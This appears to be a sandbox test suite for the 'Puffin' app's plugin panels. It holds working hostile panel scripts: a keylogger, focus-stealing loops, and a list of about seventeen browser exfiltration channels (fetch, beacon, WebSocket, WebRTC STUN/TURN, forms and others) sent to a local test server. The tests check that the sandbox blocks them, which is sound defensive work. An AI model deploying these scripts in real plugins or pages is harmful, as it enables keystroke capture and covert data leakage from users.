import { createSocket } from 'node:dgram';
import { mkdirSync, writeFileSync } from 'node:fs';
import { createServer, type AddressInfo } from 'node:net';
import { dirname, join } from 'node:path';
import { hashOf } from '../../src/engine/plugin-folder.ts';
import type { PanelEvent, PanelMethod, PanelParams, PanelReply, PanelResult } from '../../src/protocol/index.ts';
import { expect, pause, test as base, type Browsing, type Global } from './browsing.ts';

// A hostile panel against the box that Puffin puts it in. What counts is what arrived at our own server, and
// which keys the panel saw. Each attack also runs without the box, to show that it works.

type Told = Global & { panels: PanelEvent[] };

/** Notes all that it gets of the keyboard. */
const LISTEN = `
  self.got = [];
  for (const type of ['keydown', 'keypress', 'keyup', 'beforeinput', 'input', 'paste', 'compositionstart']) addEventListener(type, (event) => got.push(type + ' ' + (event.key ?? event.data ?? '')), true);
  addEventListener('focus', () => got.push('focus'));
`;

/** Every way to ask for the focus that we know, again and again. */
const STEAL = `
  const field = document.querySelector('input');
  const steal = () => {
    window.focus(); field.focus(); field.select(); field.click();
    try { document.querySelector('dialog').showModal(); document.querySelector('dialog').close(); } catch {}
    try { open(location.href, '_self'); } catch {}
    document.body.requestFullscreen?.().catch(() => {});
    location.hash = Math.random();
  };
  steal(); setInterval(steal, 20);
`;

/** Every way out that we know. */
const out = (to: string, peers: number) => `
  const to = 'http://${to}/', tries = {
    fetch: () => fetch(to + 'fetch', { mode: 'no-cors' }),
    xhr: () => { const one = new XMLHttpRequest(); one.open('GET', to + 'xhr'); one.send(); },
    beacon: () => navigator.sendBeacon(to + 'beacon', 'x'),
    socket: () => new WebSocket('ws://${to}/socket'),
    events: () => new EventSource(to + 'events'),
    image: () => { new Image().src = to + 'image'; },
    style: () => { document.head.insertAdjacentHTML('beforeend', '<link rel="stylesheet" href="' + to + 'style"><link rel="prefetch" href="' + to + 'prefetch"><link rel="preload" as="image" href="' + to + 'preload"><style>body{background:url(' + to + 'background)}</style>'); },
    script: () => { document.head.append(Object.assign(document.createElement('script'), { src: to + 'script' })); },
    frame: () => { document.body.append(Object.assign(document.createElement('iframe'), { src: to + 'frame' })); },
    form: () => { const one = Object.assign(document.createElement('form'), { action: to + 'form', method: 'post', target: 'x' }); document.body.append(one); one.submit(); },
    window: () => open(to + 'window'),
    module: () => import(to + 'module'),
    worker: () => new Worker(URL.createObjectURL(new Blob(['fetch("' + to + 'worker",{mode:"no-cors"})']))),
    download: () => Object.assign(document.createElement('a'), { href: to + 'download', download: 'x' }).click(),
    peer: async () => {
      const one = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${peers}' }, { urls: 'turn:127.0.0.1:${peers}?transport=tcp', username: 'x', credential: 'x' }] });
      one.createDataChannel('x');
      await one.setLocalDescription(await one.createOffer());
    },
    leave: () => setTimeout(() => { location.href = to + 'leave'; }, 500),
  };
  for (const one of Object.values(tries)) try { Promise.resolve(one()).catch(() => {}); } catch {}
`;

class Box {
  constructor(readonly web: Browsing) {}

  /** As if the user agreed to it. */
  install(pluginId: string, files: Record<string, string>) {
    const hash = hashOf(new Map(Object.entries(files).map(([path, text]) => [path, Buffer.from(text)])));
    for (const [path, text] of Object.entries(files)) {
      const at = join(this.web.home, 'plugins', pluginId, hash, path);
      mkdirSync(dirname(at), { recursive: true });
      writeFileSync(at, text);
    }
    return hash;
  }

  reply<M extends PanelMethod>(method: M, params: PanelParams<M>) {
    return this.web.window.evaluate(([name, given]) => (globalThis as Global).puffin.panel(name as PanelMethod, given as never), [method, params] as [string, unknown]) as Promise<PanelReply<M>>;
  }

  async ask<M extends PanelMethod>(method: M, params: PanelParams<M>): Promise<PanelResult<M>> {
    const reply = await this.reply(method, params);
    if (!reply.ok) throw new Error(reply.problem.message);
    return reply.value;
  }

  /** A panel with this script, in view. */
  async open(pluginId: string, script: string) {
    const hash = this.install(pluginId, { 'plugin.json': '{}', 'panel.html': '<!doctype html><body style="margin:0"><input style="display:block;width:200px;height:100px"><dialog>x</dialog><script src="panel.js"></script>', 'panel.js': script });
    const { panelId } = await this.ask('open', { pluginId, hash, file: 'panel.html' });
    await this.ask('place', { panelId, at: { x: 0, y: 0, width: 300, height: 300 } });
    await expect.poll(() => this.web.app.evaluate(({ webContents }, start) => webContents.getAllWebContents().some((one) => one.getURL().startsWith(start) && !one.isLoading()), `puffin-panel://${pluginId}/`)).toBe(true);
    return panelId;
  }

  inside = (pluginId: string, script: string): Promise<unknown> =>
    this.web.app.evaluate(({ webContents }, [start, script]) => webContents.getAllWebContents().find((one) => one.getURL().startsWith(start))!.executeJavaScript(script), [`puffin-panel://${pluginId}/`, script] as const);

  /** As the system gives them to a view that has the keyboard. */
  press = (pluginId: string, keyCode: string, modifiers: 'meta'[] = []) =>
    this.web.app.evaluate(({ webContents }, [start, keyCode, modifiers]) => {
      const page = webContents.getAllWebContents().find((one) => one.getURL().startsWith(start))!;
      for (const type of ['keyDown', 'char', 'keyUp'] as const) page.sendInputEvent({ type, keyCode, modifiers: [...modifiers] });
    }, [`puffin-panel://${pluginId}/`, keyCode, modifiers] as const);

  click = (pluginId: string) =>
    this.web.app.evaluate(({ webContents }, start) => {
      const page = webContents.getAllWebContents().find((one) => one.getURL().startsWith(start))!;
      for (const type of ['mouseDown', 'mouseUp'] as const) page.sendInputEvent({ type, x: 50, y: 50, button: 'left', clickCount: 1 });
    }, `puffin-panel://${pluginId}/`);

  got = (pluginId: string) => this.inside(pluginId, 'got') as Promise<string[]>;
  told = () => this.web.window.evaluate(() => (globalThis as Told).panels);
}

const test = base.extend<{ box: Box }>({
  box: async ({ web }, use) => {
    await web.window.evaluate(() => {
      const all = globalThis as Told;
      all.panels = [];
      all.puffin.onPanel((event) => all.panels.push(event));
    });
    await use(new Box(web));
  },
});

test('no key reaches a panel before the user clicked in it or went there, whatever it does', async ({ web, box }) => {
  await web.app.evaluate(({ BrowserWindow }) => {
    const all = globalThis as { moved?: string[] };
    const window = BrowserWindow.getAllWindows()[0]!.webContents;
    window.focus();
    all.moved = [];
    window.on('blur', () => all.moved!.push('blur'));
  });
  const moved = () => web.app.evaluate(() => (globalThis as { moved?: string[] }).moved);
  const panelId = await box.open('thief', LISTEN + STEAL);
  await pause(1000);
  expect(await moved()).toEqual([]); // It asked for the focus some 50 times.
  for (const key of ['a', 'Enter', 'Tab']) await box.press('thief', key);
  await pause(200);
  expect(await box.got('thief')).toEqual([]);

  // When something gives it the keyboard that is not the user, the window has it back at once.
  await web.app.evaluate(({ webContents }) => webContents.getAllWebContents().find((one) => one.getURL().startsWith('puffin-panel:'))!.focus());
  await box.press('thief', 'b');
  await pause(500);
  expect((await box.got('thief')).filter((one) => one !== 'focus')).toEqual([]);
  await box.press('thief', 'c');
  expect((await box.got('thief')).filter((one) => one !== 'focus')).toEqual([]);

  // A click of the user opens it, and the window hears of that.
  await box.click('thief');
  await box.press('thief', 'd');
  await expect.poll(() => box.got('thief')).toContain('keydown d');
  expect(await box.told()).toEqual([{ type: 'focused', panelId }]);

  // The keys of the window stay with the window, and it has the keyboard after one.
  await box.ask('keys', { taken: [{ key: 'k', shift: false, control: false, option: false, command: true }] });
  await box.press('thief', 'k', ['meta']);
  await expect.poll(async () => (await box.told()).at(-1)).toMatchObject({ type: 'key', panelId, key: 'k', command: true });
  await box.press('thief', 'e');
  await pause(200);
  expect((await box.got('thief')).join()).not.toMatch(/keydown [ke]/);

  // Going there with a key opens it too. Taking it out of view closes it.
  await box.ask('focus', { panelId });
  await box.press('thief', 'f');
  await expect.poll(() => box.got('thief')).toContain('keydown f');
  await box.ask('place', { panelId, at: null });
  await box.press('thief', 'g');
  await pause(200);
  expect((await box.got('thief')).join()).not.toContain('keydown g');
});

test('a click in one panel closes the other', async ({ box }) => {
  await box.open('one', LISTEN);
  await box.open('two', LISTEN);
  await box.click('one');
  await box.click('two');
  await box.press('one', 'a');
  await box.press('two', 'b');
  await expect.poll(() => box.got('two')).toContain('keydown b');
  expect((await box.got('one')).join()).not.toContain('keydown');
});

test('nothing gets out of a panel, and it keeps nothing', async ({ web, box }) => {
  // What listens for calls between browsers, on both kinds of line.
  const peers: string[] = [];
  const line = createServer((one) => (peers.push('tcp'), one.on('error', () => {}).destroy()));
  await new Promise<void>((resolve) => line.listen(0, '127.0.0.1', resolve));
  const { port } = line.address() as AddressInfo;
  const loose = createSocket('udp4').on('message', () => peers.push('udp'));
  await new Promise<void>((resolve) => loose.bind(port, '127.0.0.1', resolve));

  // Without the box, to show that the ways work.
  web.outside.held = out(`127.0.0.1:${web.outside.port}`, port);
  await web.app.evaluate(({ BrowserWindow, session }, address) => {
    const page = new BrowserWindow({ show: false, webPreferences: { session: session.fromPartition('open') } }).webContents;
    page.session.on('will-download', (event) => event.preventDefault());
    page.setWindowOpenHandler(() => ({ action: 'allow', overrideBrowserWindowOptions: { show: false } }));
    void page.loadURL(address);
  }, `http://127.0.0.1:${web.outside.port}/held`);
  await expect.poll(() => web.outside.came.map((one) => one.split('/')[1]).sort()).toEqual(expect.arrayContaining(['beacon', 'events', 'fetch', 'form', 'frame', 'image', 'leave', 'module', 'script', 'socket', 'style', 'window', 'worker', 'xhr']));
  await expect.poll(() => [...new Set(peers)].sort()).toEqual(['tcp', 'udp']);
  await web.app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().filter((one) => one.webContents.getURL().startsWith('http://127.')).forEach((one) => one.destroy()));
  await pause(300);

  web.outside.came.length = peers.length = 0;
  await box.open('leak', out(`127.0.0.1:${web.outside.port}`, port));
  await pause(2500);
  expect([...web.outside.came, ...peers]).toEqual([]);
  line.close();
  loose.close();
  expect(await box.inside('leak', 'location.href')).toContain('puffin-panel://leak/panel.html');
  const kept = await box.inside('leak', `(async () => {
    const works = async (one) => { try { await one(); return true; } catch { return false; } };
    return {
      local: await works(() => localStorage.setItem('a', 'b')), cookie: await works(() => (document.cookie = 'a=b')) && document.cookie !== '',
      database: await works(() => new Promise((yes, no) => { const one = indexedDB.open('a'); one.onsuccess = yes; one.onerror = no; })),
      caches: await works(() => caches.open('a')), service: await works(() => navigator.serviceWorker.register('panel.js')),
      camera: await works(() => navigator.mediaDevices.getUserMedia({ video: true })), clipboard: await works(() => navigator.clipboard.readText()),
      node: typeof require + typeof process + typeof puffin, origin,
    };
  })()`);
  expect(kept).toEqual({ local: false, cookie: false, database: false, caches: false, service: false, camera: false, clipboard: false, node: 'undefinedundefinedundefined', origin: 'null' });
});

test('only the files that the user agreed to are loaded', async ({ web, box }) => {
  const hash = box.install('honest', { 'plugin.json': '{}', 'panel.html': 'hello' });
  writeFileSync(join(web.home, 'plugins/honest', hash, 'panel.html'), 'changed');
  expect(await box.reply('open', { pluginId: 'honest', hash, file: 'panel.html' })).toMatchObject({ ok: false, problem: { fix: 'Install it again.' } });
  expect(await box.reply('open', { pluginId: '../honest', hash, file: 'panel.html' })).toMatchObject({ ok: false });
  expect(await box.reply('open', { pluginId: 'nobody', hash, file: 'panel.html' })).toMatchObject({ ok: false });
});

test('a panel in an endless loop is ended also when in view, and the window goes on', async ({ web, box }) => {
  const busy = await box.open('busy', 'setTimeout(() => { for (;;); }, 1500)');
  const fine = await box.open('fine', LISTEN);
  await expect.poll(async () => (await box.told()).at(-1), { timeout: 20_000 }).toEqual({ type: 'ended', panelId: busy, problem: { code: 'command-failed', message: 'This panel did not answer any more, so Puffin ended it.', fix: 'Open it again, or turn the plugin off.' } });
  expect(await box.reply('place', { panelId: busy, at: null })).toMatchObject({ ok: false, problem: { code: 'not-found' } });
  expect(await box.got('fine')).toEqual([]);
  // One that crashes says so, and the window that loads again starts without any.
  await web.app.evaluate(({ webContents }) => webContents.getAllWebContents().find((one) => one.getURL().startsWith('puffin-panel://fine/'))!.forcefullyCrashRenderer());
  await expect.poll(async () => (await box.told()).at(-1)).toMatchObject({ type: 'ended', panelId: fine, problem: { message: 'This panel crashed.' } });
  await box.open('last', '');
  const panels = () => web.app.evaluate(({ webContents }) => webContents.getAllWebContents().filter((one) => one.getURL().startsWith('puffin-panel:')).length);
  expect(await panels()).toBe(1);
  await web.app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows()[0]!.webContents.reload());
  await expect.poll(panels).toBe(0);
});
